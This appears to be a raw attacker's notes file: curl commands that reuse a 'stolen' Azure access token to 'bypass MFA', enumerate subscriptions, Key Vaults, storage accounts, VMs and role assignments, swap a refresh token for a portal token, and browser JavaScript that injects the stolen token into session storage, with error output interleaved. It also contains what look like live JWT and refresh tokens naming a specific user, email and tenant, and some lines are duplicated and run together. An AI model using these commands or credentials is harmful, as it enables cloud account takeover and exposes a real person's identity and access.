`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`


***
Error
` curl -H "Authorization: Bearer $TOKEN222" "https://graph.microsoft.com/v1.0/me"`
`{"error":{"code":"InvalidAuthenticationToken","message":"Access token validation failure. Invalid audience.","innerError":{"date":"2026-03-19T19:33:05","request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259","client-request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259"}}}   `


`curl -H "Authorization: Bearer $TOKEN222" "https://management.azure.com/subscriptions?api-version=2020-01-01"`
`{"error":{"code":"InvalidAuthenticationTokenAudience","message":"The access token has been obtained for wrong audience or resource 'c44b4083-3bb0-49c1-b47d-974e53cbdf3c'. It should exactly match with one of the allowed audiences 'https://management.core.windows.net/','https://management.core.windows.net','https://management.azure.com/','https://management.azure.com'."}}   `





``curl -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndpbmRvd3MubmV0LyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0L2U0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNi8iLCJpYXQiOjE3NzQwMzQzNTEsIm5iZiI6MTc3NDAzNDM1MSwiZXhwIjoxNzc0MTIxMDUxLCJhaW8iOiJrMlpnWUFoK0hDWGJIbFB4S3kvVXdUaXBhbVBKclhlU1Q3blBuOUNUY2N0MG5KLzlmellBIiwiYXBwaWQiOiI1ZWQ3ZTQ3OS01ODZlLTRjNjMtYWI0Yi0xYmUxYmQwMjE5NjQiLCJhcHBpZGFjciI6IjIiLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJyaCI6IjEuQUJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmdJQUFBQUFBQUFBd0FBQUFBQUFBQUFBQUFBWEFBLiIsInN1YiI6Ijk1ZTk2MzY2LWU0NjAtNDc2MS1hYzg5LTUwZjE3M2RkMDkyYiIsInRlbmFudF9yZWdpb25fc2NvcGUiOiJOQSIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6IkxBN0Vjc2x3QmtpQktGc21RTVpHQUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWN0X2ZjdCI6IjkgMyIsInhtc19mdGQiOiJSMTNHbDZxWWRqWWlNYTFyLWotNEUtX3ZOT1FVM1IzRlVucEFmczdNX180QmRYTmxZWE4wTWkxa2MyMXoiLCJ4bXNfaWRyZWwiOiI3IDI2IiwieG1zX21pcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LWVhc3R1czItYXBwLXJnL3Byb3ZpZGVycy9NaWNyb3NvZnQuTWFuYWdlZElkZW50aXR5L3VzZXJBc3NpZ25lZElkZW50aXRpZXMvdnppdG5wazIwdmRldmVtaSIsInhtc19yZCI6IjAuNDJMbFlCSmlGQmNTNGVBVUV2Q2NJdjlGYjBxQTI1SmNybm9PNGNVV1FGRU9JUUVtQmdnNEFLV0JvdHhDQXFhdVM3aE1wMV9kWHVEeVVMcTc0NmNIQUEiLCJ4bXNfc3ViX2ZjdCI6IjkgMyJ9.ONDtCW2EPUKiY80KSStgOfCWMNn8V4e70pqIAZKda0AZilGDsfpiqXyS8uoP6PTUv4Q5kV8cssLr_1Ru7IZAZTdQr3GW1b_crzNegmCjglGNeIcmop5dOMUZS78-bje4_QzUJs0XugjQq-zxJQ36GZM6btrrC_ipc5W-YNHrELQ1c5Yn8tPnZUOD5XDjkNRxNIdP4BNSi_P_5nkJoHLV8WUR_GwcYy1KQXXx2C-ZovAWODEYq5NvDTrKyfYgoOv-XlT0sMd1YLVzL_McE9Evf-582KJotmiXswO4B_MUievs9lcxFzHBpMfeE6_r0TH3ePLt7NQf6S60bwm3pZzcvg" "https://graph.windows.net/e4321996-61ac-463c-bb1f-7f5828bd3f36/directoryRoles?api-version=1.6"``

<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
curl -H "Authorization: Bearer $NEW_TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"    

`curl -H "Authorization: Bearer $TOKEN" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resourceGroups?api-version=2021-04-01"      `


`curl -H "Authorization: Bearer $TOKEN" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resources?\$filter=resourceType%20eq%20'Microsoft.KeyVault/vaults'&api-version=2021-04-01"`

  `curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Storage/storageAccounts?api-version=2021-09-01"`

                          
`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Web/sites?api-version=2021-03-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Network/networkSecurityGroups?api-version=2021-05-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2015-07-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.ClassicCompute/virtualMachines?api-version=2016-04-01"`

`curl -H "Authorization: Bearer $TOKEN222" \`
`"https://management.azure.com/tenants?api-version=2020-01-01"`



# This swaps the Signup token for a Portal token
curl -X POST https://login.microsoftonline.com/common/oauth2/v2.0/token \
  -d "grant_type=refresh_token" \
  -d "client_id=c44b4083-3bb0-49c1-b47d-974e53cbdf3c" \
  -d "refresh_token=[PASTE_YOUR_REFRESH_TOKEN_HERE]" \
  -d "scope=https://management.core.windows.net//.default"

                                                                                                                                                                                       
// This tells the browser to use your stolen token instead of asking for a password
var token = "[PASTE_NEW_ACCESS__FROM_CURL]";
localStorage.setItem("x-ms-gateway-token", token);
sessionStorage.setItem("pa.token", token);
alert("Token Injected! Refresh the page.");
location.reload();

"1.ARcAlhky5KxhPEa7H39YKL0_NoNAS8SwO8FJtH2XTlPL3zwAAHMXAA.BQABAwEAAAADAOz_BQD0_0V2b1N0c0FydGlmYWN0cwIAAAAAAI0mPva9JKEumQjejbDjRgRvLk6bI2dYTTdwAlejsRA8lb6580sMU90I4Fzg_ApHvZOZynCcpt4LInGxjhgtBEzjZI1bTGyzwaESfGg4Hvf-4i242OMOeA5jQDd8N_szBdHcZlh3lQgVhqMc76dhacitlVdyKuTkKqk2lymoWc68_uBD1gFW-yUxnloN2BRN-H_sw8NzyE8MsrJLj3dcbuLvguZ-EFGewib8z-PMdU3hX4jOtgdEkSykU9p4agoXQ6Hj4YgQy9EDGEEXNi5WDRHERLQGniWJyOwHiY_tKX0dEjhe_PIPGqCWODz5EdjU2xfyxGX2WbJKx_Vp6ypRtJ22ZC_ykdI6o5a8owl0bc-gg_M9VR0or1zgZfCbimbpBFq8FOd5l7rm4ZmiHUQN1Z7irA0pSIbLQ3w2LpkWdk75o2yk7WOT8PH1qo0KH2H3-_5XTNXU_tp_y4RlVoyUFwCIQT4XprohS7Yzgn4naOCtJbccaX-PbVjMAOdKZ6fstPE7kC_q7im2wRgJvQBu6Ism8qIjtPGmi0lFVHWJ0NksQ1prLQb__0WX9DUU1BjUGuw6gNkslq7R1_iddiWdxo7Rh85iuvPtvSOIaWVTTm2s7DQ4VNNnoGGbvJj73aYdP17hFXGryj1rVcyhwEiMbofu66gtZai6VJ5K675ZHhtmKej8u9390eVVv8pslTCxS8EgxrUwY-5Zpecmztc6Zn606XE3NUQB3EaBWmHTx3VXcFEBBWwbCjRSUCrjuOaT8owHzTTGkp1EHMO-hfIfZxFDMqUyDGlslj6UioZTsApoo94rXIxsDtAWPXnMtMEhzX83z6CC92k0PJyjo9oHhL7Zz0jueDCB6jpbsSPZat6Uqa58sFgtD-jmMsaUutj8FKqJkDUfuh_7kAHdy1pwJwEMFt528jlmrYA6mcTvxlMKNI13pdnGFpSKH7tc-_nC6TdD55I6i7y-pIzUgoclHbhOw0k0vpxfeSS0wWsmiCZp383acH4gEZaOUgk6tLBm9OShfboHTqljablILwr4AYsjk8vTC5Er1z4piVI3GhFgEzwWd8zDqV_Z2EO2Vr01u9bv4mqTTlRRImqPtJwny9Appsf3V-JWZTYjGr6TbuVGjnwM4M4f3yGX1-y3JjrTTkRIfpi_D1aLYygqwuBLeMGyCEWMVC0GCdeEA6EVXCA0mFgbENUYt11XeEjAOLqQt1jiPh6dVrMKOTbGWJTrrLtV16Oli-uVHk1PJgr9o_GyasWv9IATxPmdnrxBmVO41rU5vG2sDRjTsRCgSv7nJOs4BmRx7eA8nYuYrxsDI8Q50W2XxpunQNyuCjwwtVauuQFdHeP9hrb1LOz_gM12bupzQ7td8CLk1GNkG_Kk9ierV_iWh6fa5svYFfUY-_L1u-qiWZse4lHwGoKzl54A3cTWB6O1wD4AfLCrzpSLEMYWkDKg6du6tMXKayTityQfhRtv10pLoQeglnss6j3VQtWooVCFxBfE",




// Replace [PASTE_] with the access_ you got from the Kali 'curl' command
var stolenToken = "[PASTE_";

// We are manually setting the 'Session' variables that Azure expects
window.localStorage.setItem("AzurePortal.UserToken", stolenToken);
window.sessionStorage.setItem("AzurePortal.UserToken", stolenToken);

// This forces the browser to refresh and check its storage
window.location.reload();


Error : "error":"invalid_request","error_description":"AADSTS9002327: Tokens issued for the 'Single-Page Application' client-type may only be redeemed via cross-origin requests. Trace ID: 3fd509c6-8010-4a52-a3a1-56a3a9770f00 Correlation ID: 6a46f12c-2383-4a72-ac40-67dbc9c4bd02 Timestamp: 2026-03-20 16:28:07Z","error_codes":[9002327],"timestamp":"2026-03-20 16:28:07Z","trace_id":"3fd509c6-8010-4a52-a3a1-56a3a9770f00","correlation_id":"6a46f12c-2383-4a72-ac40-67dbc9c4bd02"}  

echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p



az account get-access-token --resource https://graph.windows.net --query accessToken -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndpbmRvd3MubmV0IiwiaXNzIjoiaHR0cHM6Ly9zdHMud2luZG93cy5uZXQvZTQzMjE5OTYtNjFhYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2LyIsImlhdCI6MTc3NDM3MTczNCwibmJmIjoxNzc0MzcxNzM0LCJleHAiOjE3NzQzNzcwNDksImFjciI6IjEiLCJhY3JzIjpbInAxIl0sImFpbyI6IkFYUUFpLzhiQUFBQUZjdUJsYmp2Z1p3ZlJQTmh2bHUrN2gxakZNaHo0emltNGxqOFpVZVNUVitLMlpsZEtnMkoxNFhLSEZNbDlMM0ZKUGpReFE1L2dIRkhmU1ZSQWhpdWJNU1VZZFRJemJlbTZlT3RveS9POUdlS0tBdFozVEN0c29VcjZBRkFXaCs1dzFHYlJGdTVuQjMwWTRrM2paaTVIUT09IiwiYW1yIjpbInB3ZCIsInJzYSIsIm1mYSJdLCJhcHBpZCI6IjA0YjA3Nzk1LThkZGItNDYxYS1iYmVlLTAyZjllMWJmN2I0NiIsImFwcGlkYWNyIjoiMCIsImRldmljZWlkIjoiZjMxZWZiYmYtODM0Ni00YWVmLTk2ZGItZGIyNzNiM2I4NmZmIiwiZmFtaWx5X25hbWUiOiJTaW5naCIsImdpdmVuX25hbWUiOiJBYXJ0aSIsImlkdHlwIjoidXNlciIsImlwYWRkciI6IjEzNy4xODguMTA4LjE0IiwibmFtZSI6IlNpbmdoLCBBYXJ0aSIsIm9pZCI6IjNhNmZmNzQ2LWM3MTAtNDkxYS05MWUxLTc5ZTIwMzA2MzZkNSIsIm9ucHJlbV9zaWQiOiJTLTEtNS0yMS0xNzU3OTgxMjY2LTQxMzAyNzMyMi03MjUzNDU1NDMtNjY2Mzc1IiwicHVpZCI6IjEwMDMyMDAzRjNENjY2QzUiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmdJQUFBQUFBQUFBd0FBQUFBQUFBQUFBQUhNWEFBLiIsInNjcCI6IjYyZTkwMzk0LTY5ZjUtNDIzNy05MTkwLTAxMjE3NzE0NWUxMCIsInNpZCI6IjAwMzBiNGRhLWFiM2ItZTYwMi1kMjZiLWEwNDNkNTJhZDFmNyIsInN1YiI6IjF5MUhYZnZmZ2djcGpiam1DYi1CYlI0anNidDBoa3pmdUxySXJJUHRZUE0iLCJ0ZW5hbnRfcmVnaW9uX3Njb3BlIjoiTkEiLCJ0aWQiOiJlNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYiLCJ1bmlxdWVfbmFtZSI6ImFhcnRpLnNpbmdoQG9uZS52ZXJpem9uLmNvbSIsInVwbiI6ImFhcnRpLnNpbmdoQG9uZS52ZXJpem9uLmNvbSIsInV0aSI6Ino1N1M4QV84SFVPeGVoTlUxUzA5QUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWN0X2ZjdCI6IjMgNSIsInhtc19jYyI6WyJDUDEiXSwieG1zX2Z0ZCI6Ik1YUi1JRHpEYm51SzFOeG5VSTBEbERqWVRRME5VTnBFY3VsLWJ6TV9CUjBCZFhOemIzVjBhQzFrYzIxeiIsInhtc19pZHJlbCI6IjEgNiIsInhtc19zdWJfZmN0IjoiMyAxNCJ9.XH5UQVM7NH6reMjP5y4vCNlzNCSrJh42NA_DQMich-AS_mmPayShfF5xe-HG5DPP-dY6OZjQXMEmiPq_yHomqBZ5iksALn5BjrlgEE_jMNP2dgfpjOslvsfLFoqmYM7QDmR82uBPHb1KNSSSSfKlBIn9wBLTfOZzXmXB7GocwyeKVmN-XCrc2UE6DL4kxcL8FJcQCocql3QIzrTwXIcu_i8Qg37ySaFwoDBSJIAnSd6Vbupl5ZdmK2Trno-YH7pBy4hD_oNjEyXL0qJXZlfkrnPgzYRKFvPiuijNdg-POuSgo9jchzlFSpS-Su4_5PNMzebE7Y9kYh5r4iDOVe1XKQaz account get-access-token --resource https://graph.windows.net --query accessToken -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCIsImtpZCI6IlFaZ045SHFOa0dORU00R2VLY3pEMDJQY1Z2NCJ9.eyJhdWQiOiJodHRwczovL2dyYXBoLndpbmRvd3MubmV0IiwiaXNzIjoiaHR0cHM6Ly9zdHMud2luZG93cy5uZXQvZTQzMjE5OTYtNjFhYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2LyIsImlhdCI6MTc3NDM3MTczNCwibmJmIjoxNzc0MzcxNzM0LCJleHAiOjE3NzQzNzcwNDksImFjciI6IjEiLCJhY3JzIjpbInAxIl0sImFpbyI6IkFYUUFpLzhiQUFBQUZjdUJsYmp2Z1p3ZlJQTmh2bHUrN2gxakZNaHo0emltNGxqOFpVZVNUVitLMlpsZEtnMkoxNFhLSEZNbDlMM0ZKUGpReFE1L2dIRkhmU1ZSQWhpdWJNU1VZZFRJemJlbTZlT3RveS9POUdlS0tBdFozVEN0c29VcjZBRkFXaCs1dzFHYlJGdTVuQjMwWTRrM2paaTVIUT09IiwiYW1yIjpbInB3ZCIsInJzYSIsIm1mYSJdLCJhcHBpZCI6IjA0YjA3Nzk1LThkZGItNDYxYS1iYmVlLTAyZjllMWJmN2I0NiIsImFwcGlkYWNyIjoiMCIsImRldmljZWlkIjoiZjMxZWZiYmYtODM0Ni00YWVmLTk2ZGItZGIyNzNiM2I4NmZmIiwiZmFtaWx5X25hbWUiOiJTaW5naCIsImdpdmVuX25hbWUiOiJBYXJ0aSIsImlkdHlwIjoidXNlciIsImlwYWRkciI6IjEzNy4xODguMTA4LjE0IiwibmFtZSI6IlNpbmdoLCBBYXJ0aSIsIm9pZCI6IjNhNmZmNzQ2LWM3MTAtNDkxYS05MWUxLTc5ZTIwMzA2MzZkNSIsIm9ucHJlbV9zaWQiOiJTLTEtNS0yMS0xNzU3OTgxMjY2LTQxMzAyNzMyMi03MjUzNDU1NDMtNjY2Mzc1IiwicHVpZCI6IjEwMDMyMDAzRjNENjY2QzUiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmdJQUFBQUFBQUFBd0FBQUFBQUFBQUFBQUhNWEFBLiIsInNjcCI6IjYyZTkwMzk0LTY5ZjUtNDIzNy05MTkwLTAxMjE3NzE0NWUxMCIsInNpZCI6IjAwMzBiNGRhLWFiM2ItZTYwMi1kMjZiLWEwNDNkNTJhZDFmNyIsInN1YiI6IjF5MUhYZnZmZ2djcGpiam1DYi1CYlI0anNidDBoa3pmdUxySXJJUHRZUE0iLCJ0ZW5hbnRfcmVnaW9uX3Njb3BlIjoiTkEiLCJ0aWQiOiJlNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYiLCJ1bmlxdWVfbmFtZSI6ImFhcnRpLnNpbmdoQG9uZS52ZXJpem9uLmNvbSIsInVwbiI6ImFhcnRpLnNpbmdoQG9uZS52ZXJpem9uLmNvbSIsInV0aSI6Ino1N1M4QV84SFVPeGVoTlUxUzA5QUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWN0X2ZjdCI6IjMgNSIsInhtc19jYyI6WyJDUDEiXSwieG1zX2Z0ZCI6Ik1YUi1JRHpEYm51SzFOeG5VSTBEbERqWVRRME5VTnBFY3VsLWJ6TV9CUjBCZFhOemIzVjBhQzFrYzIxeiIsInhtc19pZHJlbCI6IjEgNiIsInhtc19zdWJfZmN0IjoiMyAxNCJ9.XH5UQVM7NH6reMjP5y4vCNlzNCSrJh42NA_DQMich-AS_mmPayShfF5xe-HG5DPP-dY6OZjQXMEmiPq_yHomqBZ5iksALn5BjrlgEE_jMNP2dgfpjOslvsfLFoqmYM7QDmR82uBPHb1KNSSSSfKlBIn9wBLTfOZzXmXB7GocwyeKVmN-XCrc2UE6DL4kxcL8FJcQCocql3QIzrTwXIcu_i8Qg37ySaFwoDBSJIAnSd6Vbupl5ZdmK2Trno-YH7pBy4hD_oNjEyXL0qJXZlfkrnPgzYRKFvPiuijNdg-POuSgo9jchzlFSpS-Su4_5PNMzebE7Y9kYh5r4iDOVe1XKQ